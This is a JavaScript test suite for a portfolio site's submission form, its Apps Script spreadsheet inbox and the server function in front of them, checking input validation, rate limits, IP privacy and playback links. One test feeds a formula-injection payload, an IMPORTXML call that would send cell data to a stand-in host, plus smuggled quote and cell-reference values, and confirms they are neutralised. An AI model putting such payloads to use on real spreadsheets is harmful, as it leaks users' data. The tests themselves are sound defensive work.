/* What the page sends goes through the real server function and the real inbox
   script, with a list in place of the Google Sheet. */
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFile } from 'node:fs/promises'
import vm from 'node:vm'
import { chromium } from 'playwright'
import { POST, visitor } from '../api/submit.mjs'

const site = process.env.PORTFOLIO_URL ?? 'http://localhost:3000'
const source = await readFile(new URL('./submit-inbox.gs', import.meta.url), 'utf8')
function inbox() {
  const tab = rows => ({ getLastRow: () => rows.length, appendRow: row => rows.push([...row]) })
  const rows = [], overflow = [], memory = { SECRET: 'open sesame' }, cache = {}, tabs = [tab(rows)]
  const book = { getSheets: () => tabs, getSheetByName: () => tabs[1] ?? null, insertSheet: (_, at) => tabs[at] = tab(overflow) }
  const script = vm.createContext({
    console: { error() {} },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: text => ({ setMimeType: () => text }) },
    CacheService: { getScriptCache: () => ({ get: key => cache[key] ?? null, put: (key, value) => { cache[key] = value } }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: key => memory[key] ?? null, setProperty: (key, value) => { memory[key] = value } }) },
    SpreadsheetApp: { getActiveSpreadsheet: () => book },
    Utilities: { formatDate: () => '2026-12-28' },
  })
  vm.runInContext(source, script)
  const post = contents => script.doPost({ postData: { contents } })
  let n = 0
  const answer = entry => JSON.parse(post(JSON.stringify({ text: 'hi', secret: 'open sesame', from: (n++).toString(16).padStart(64, '0'), theme: 'dark', data: 'abc', ...entry })))
  return { rows, overflow, post, answer, sends: entry => answer(entry).ok }
}

test('the inbox only takes entries, and never runs one as a formula', () => {
  const { rows, overflow, sends, post } = inbox()
  assert.ok(sends({ text: '=IMPORTXML("https://x.test/?"&B2)' }))
  assert.deepEqual(rows[1], ['2026-12-28', '\'=IMPORTXML("https://x.test/?"&B2)', 'https://defne.io/word2visual#poem-dark=abc'])
  for (const bad of [{ text: ' ' }, { text: '\u200b\u{e0041}' }, { text: 5 }, { text: 'a'.repeat(1001) }, { theme: 'x"' }, { secret: undefined }, { secret: 'wrong' }, { from: undefined }, { from: '=A1' }, { data: '"&B2' }, { data: 'a'.repeat(20001) }]) assert.equal(sends(bad), false)
  assert.equal(post('not json'), '{"ok":false,"later":false}')
  // what can't be seen is taken out
  assert.ok(sends({ text: 'h\u{e0041}i\u202e ❤️👩‍💻' }))
  assert.equal(rows[2][1], "'hi ❤️👩‍💻")
  assert.equal(rows.length, 3)
  // ten from one visitor
  const { answer } = inbox()
  for (let i = 0; i < 10; i++) assert.ok(answer({ from: 'a'.repeat(64) }).ok)
  assert.deepEqual(answer({ from: 'a'.repeat(64) }), { ok: false, later: true })
  // a flood fills the first tab, and somebody else's entry is still kept
  for (let i = 0; i < 400; i++) sends({})
  assert.equal(rows.length, 301)
  assert.ok(sends({ text: 'a real one' }))
  assert.equal(overflow.at(-1)[1], "'a real one")
  for (let i = 0; i < 5000; i++) sends({})
  assert.equal(rows.length + overflow.length, 5002)
})

/** Puts the inbox behind the server function. */
function connect(t, post) {
  const real = globalThis.fetch, sent = []
  Object.assign(process.env, { SUBMIT_INBOX: 'https://inbox.test/exec', SUBMIT_SECRET: 'open sesame' })
  globalThis.fetch = async (url, { body }) => { assert.equal(url, 'https://inbox.test/exec'); sent.push(JSON.parse(body)); return new Response(post(body)) }
  t.after(() => { globalThis.fetch = real })
  return sent
}
const ask = (body, headers = {}) => POST(new Request('https://defne.io/api/submit', { method: 'POST', body, headers: { 'x-vercel-forwarded-for': '203.0.113.7', 'sec-fetch-site': 'same-origin', ...headers } }))

test('one visitor can only send ten, and nothing says who they are', async t => {
  const { rows, post } = inbox(), sent = connect(t, post), body = JSON.stringify({ text: 'hi', theme: 'dark', data: 'abc', from: 'b'.repeat(64), secret: 'mine' })
  for (let i = 0; i < 10; i++) assert.equal((await ask(body)).status, 200)
  const refused = await ask(body)
  assert.equal(refused.status, 429)
  assert.deepEqual(await refused.json(), { ok: false, later: true })
  // somebody else still can
  assert.equal((await ask(body, { 'x-vercel-forwarded-for': '203.0.113.8' })).status, 200)
  assert.equal(rows.length, 12)
  assert.ok(!JSON.stringify([rows, sent]).includes('203.0.113'))
  assert.ok(rows.every(row => row.length === 3 && !sent.some(({ from }) => row.includes(from))))
  // the page is the only way in
  for (const site of ['cross-site', 'none']) assert.equal((await ask(body, { 'sec-fetch-site': site })).status, 403)
  assert.equal((await ask('x'.repeat(30_001))).status, 413)
  assert.deepEqual(await (await ask('not json')).json(), { ok: false })
  delete process.env.SUBMIT_SECRET
  assert.equal((await ask(body)).status, 503)
  // all the addresses of one home count as one visitor
  assert.equal(visitor('2001:db8:1:2:aaaa::1'), visitor('2001:0db8:0001:0002:bbbb:0:0:9'))
  assert.notEqual(visitor('2001:db8:1:2::1'), visitor('2001:db8:1:3::1'))
  assert.equal(visitor('2001:db8::1'), '2001:db8:0:0')
  assert.equal(visitor('::ffff:203.0.113.7'), '203.0.113.7')
})

test('an entry is sent once, and its link plays it back', { timeout: 90_000 }, async t => {
  const browser = await chromium.launch()
  t.after(() => browser.close())
  const page = await (await browser.newContext({ colorScheme: 'dark', reducedMotion: 'reduce', viewport: { width: 900, height: 600 } })).newPage()
  page.setDefaultTimeout(15_000)
  const { rows, post } = inbox(), errors = []
  let down = true
  page.on('pageerror', error => errors.push(error.message))
  connect(t, post)
  await page.route('**/api/submit', async route => {
    if (down) return route.abort()
    const answer = await ask(route.request().postData())
    await route.fulfill({ status: answer.status, body: await answer.text() })
  })
  await page.goto(site + '/word2visual')
  await page.getByRole('link', { name: 'submit writing' }).click()
  await page.waitForURL(site + '/submit')
  await page.waitForFunction(() => document.activeElement?.matches('[data-story]'))
  const button = name => page.getByRole('button', { name, exact: true }), status = page.getByRole('status')
  assert.equal(await button('send').count(), 0)
  const text = 'my blue bike got stolen '
  // a word that was taken back is never sent
  await page.keyboard.type('pink ')
  await page.locator('[data-key^="pink"][aria-pressed=true]').waitFor()
  for (let i = 0; i < 5; i++) await page.keyboard.press('Backspace')
  await page.keyboard.type(text)
  await page.mouse.move(40, 200)
  await page.mouse.move(60, 400, { steps: 5 })

  // a failed try keeps the writing
  await button('send').click()
  await status.getByText('Couldn’t send it').waitFor()
  assert.equal(await page.locator('[data-story]').textContent(), text)
  down = false
  await button('send').click()
  await status.getByText('Sent. Thank you.').waitFor()
  assert.equal(rows.length, 2)
  assert.equal(rows[1][1], "'" + text)
  assert.equal(await button('send').count(), 0)

  // the same words and mouse moves, from the link in the sheet
  const link = new URL(rows[1][2]), sent = await page.context().newPage()
  sent.setDefaultTimeout(15_000)
  await sent.goto(site + link.pathname + link.hash)
  await sent.locator('[data-shared] [data-story]').waitFor()
  assert.equal(await sent.locator('[data-story]').textContent(), text)
  assert.equal(await sent.locator('main').getAttribute('data-theme'), 'dark')
  const { strokes, on } = await sent.evaluate(async data => {
    const bytes = Uint8Array.from(atob(data.replaceAll('-', '+').replaceAll('_', '/')), c => c.charCodeAt(0))
    return JSON.parse(await new Response(new Blob([bytes]).stream().pipeThrough(new DecompressionStream('deflate-raw'))).text())
  }, link.hash.split('=')[1])
  assert.ok(strokes.length)
  assert.deepEqual(on, ['blue#0'])

  await button('write another').click()
  await page.waitForFunction(() => !document.querySelector('[data-story]').textContent && document.activeElement?.matches('[data-story]'))
  await page.keyboard.insertText('a'.repeat(1001))
  await status.getByText('too long').waitFor()
  assert.equal(await button('send').count(), 0)
  assert.deepEqual(errors, [])
})
